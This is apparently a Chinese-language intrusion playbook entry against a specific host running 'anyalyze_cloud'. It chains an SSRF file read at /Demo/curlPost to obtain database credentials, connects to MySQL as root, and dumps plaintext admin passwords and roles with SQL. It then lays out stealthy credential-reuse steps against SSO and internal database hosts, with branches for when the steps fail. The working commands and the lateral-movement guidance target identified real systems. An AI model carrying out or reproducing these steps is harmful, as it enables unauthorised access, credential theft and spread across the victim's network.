## anyalyze_cloud 后台口令明文存储直读（MySQL 3306）

### 1. 链路与前置
- 入口：`mysql://23.225.6.82:3306`（MySQL 5.7.44-log，`root@%`，Super_priv + File_priv，secure_file_priv=/var/lib/mysql-files/）
- 凭据来源（链路上游，本例）：同主机 `GET /Demo/curlPost?url=file:///...` 未授权 server-side request validation 文件读取 → config/database.php → DB 口令。**不是字典猜出来的**，命中后只试 1~2 次即停。
- ACL 判定：用不存在的用户连一次，回 `1045 Access denied` = ACL 已放行可验口令；回 `1130 Host ... is not allowed` = IP 白名单，改走 SSRF 回连 127.0.0.1:3306。

### 2. 复现步骤

```bash
# 2.1 root 直连成立（口令走环境变量，别写死）
MYSQL_PWD="$DB_PASS" mysql -h 23.225.6.82 -P 3306 -u root -e "select version(),current_user();"
# 期望：5.7.44-log | root@%
```

```sql
-- 2.2 确认库与口令列（无表名线索时先扫 information_schema）
SHOW DATABASES;                       -- 命中 anyalyze_cloud（另有 mm_stat，23 张统计表）
SELECT table_name,column_name,data_type
FROM information_schema.columns
WHERE table_schema='anyalyze_cloud'
  AND (column_name LIKE '%pass%' OR column_name LIKE '%salt%');

-- 2.3 一条 SQL 出「账号 + 明文口令 + 角色」
--     本产品 sys_user.sys_role_ids 为逗号分隔的角色自增 id，必须用 find_in_set
SELECT u.username,u.password,u.salt,u.status,r.role_name,r.code
FROM anyalyze_cloud.sys_user u
LEFT JOIN anyalyze_cloud.sys_role r ON find_in_set(r.id,u.sys_role_ids)
ORDER BY u.username;
```

### 3. 判据与命中结果（本次实测）
- `password` 列为 `varchar(64)` 且**肉眼可读明文**，`salt` 列**全为 NULL** → 明文存储成立，无需任何破解。
- 返回 5 个账号 / 6 条角色行：`admin` 同时挂 `管理员(admin)` 与 `老板(boss)` 两个角色 = 超管；其口令为 6 位纯数字弱口令。其余账号口令呈现「用户名拼音 + 1234」派生模式，运维/运营/老板角色齐全。
- 口令原文见 finding 441（本条目按规范脱敏，正文不落原值）；判定依据是 **DB 中存储的登录口令原文**，不是猜测。

### 4. 后台登录回放（本例失败，但不是漏洞不成立）
```bash
curl -sS -D - -o /dev/null --noproxy '*' http://23.225.6.82:8001/index.php
# HTTP 404 File not found（openresty/PHP-FPM，root=/home/backend/admin/public 下无 index.php）
```
后台前端 8001 与 tongji 域名当时未部署/不可达，故未能完成一次在线登录；这不影响凭据有效性——它就是应用自身存进 `sys_user.password` 的登录口令。

### 5. 拿到明文口令之后怎么用（低噪声）
1. 先在同目标的后台登录口试 **1 次**（有验证码/锁定的口按锁定策略算配额，别连打）。
2. 再在**同源**目标做凭据复用：同域 SSO、内网 `192.168.100.141:3306` / `192.168.100.198:3306` 等后台与 DB、云上 MySQL 实例。每账号 1~2 次，禁止在线喷洒（离线 hash 比对可以）。
3. 明文口令表本身是高价值资产：多账号多角色（管理员/老板/运营负责人），比单点超管更适合判「谁在管这套系统」。

### 6. 失败分支
- `salt` 非空或 `password` 是 md5/argon 等 → 明文结论不成立，转离线破解或换路径。
- `find_in_set` 结果为空 → 该产品角色关联可能是 `sys_user_role` 关联表，或 `sys_role_ids` 存的是角色 code 而非自增 id；按 `information_schema.key_column_usage` 找外键再改 join。
- 表/库不存在 → 换 `mm_stat` 等相邻库再扫一遍 `information_schema.columns`，不要假设库名。
